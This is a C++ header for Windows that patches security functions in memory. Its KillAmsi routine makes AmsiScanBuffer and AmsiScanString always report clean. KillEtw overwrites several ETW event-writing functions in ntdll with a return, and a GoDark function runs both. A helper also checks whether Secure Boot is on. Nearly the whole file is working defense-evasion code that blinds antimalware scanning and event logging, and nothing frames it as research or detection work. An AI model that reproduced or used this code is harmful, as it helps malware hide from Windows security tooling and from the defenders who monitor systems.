#pragma once
#include <windows.h>
#include <winternl.h>

// Patch a function prologue to a fixed byte sequence.
static bool PatchBytes(void* fn, const BYTE* rep, size_t n) {
    if (!fn) return false;
    DWORD old = 0;
    if (!VirtualProtect(fn, n, PAGE_EXECUTE_READWRITE, &old)) return false;
    memcpy(fn, rep, n);
    VirtualProtect(fn, n, old, &old);
    FlushInstructionCache(GetCurrentProcess(), fn, n);
    return true;
}

// AMSI: force AmsiScanBuffer/AmsiScanString to report CLEAN.
// xor eax,eax ; ret -> S_OK with result 0 (AMSI_RESULT_CLEAN)
static void KillAmsi() {
    HMODULE a = LoadLibraryW(L"amsi.dll");
    if (!a) return;
    static const BYTE clean[] = { 0x33, 0xC0, 0xC3 };
    PatchBytes((void*)GetProcAddress(a, "AmsiScanBuffer"), clean, sizeof(clean));
    PatchBytes((void*)GetProcAddress(a, "AmsiScanString"), clean, sizeof(clean));
}

// ETW: RET out of the write path so nothing lands.
static void KillEtw() {
    static const BYTE ret[] = { 0xC3 };
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return;
    PatchBytes((void*)GetProcAddress(n, "EtwEventWrite"), ret, 1);
    PatchBytes((void*)GetProcAddress(n, "EtwEventWriteFull"), ret, 1);
    PatchBytes((void*)GetProcAddress(n, "EtwEventWriteEx"), ret, 1);
    PatchBytes((void*)GetProcAddress(n, "NtTraceEvent"), ret, 1);
}

// Secure Boot state from the firmware variable.
static bool SecureBootOn() {
    DWORD v = 0, s = sizeof(v);
    return RegGetValueW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\SecureBoot\\State",
                        L"UEFISecureBootEnabled", RRF_RT_REG_DWORD, nullptr, &v, &s) == ERROR_SUCCESS && v;
}

static void GoDark() { KillEtw(); KillAmsi(); }
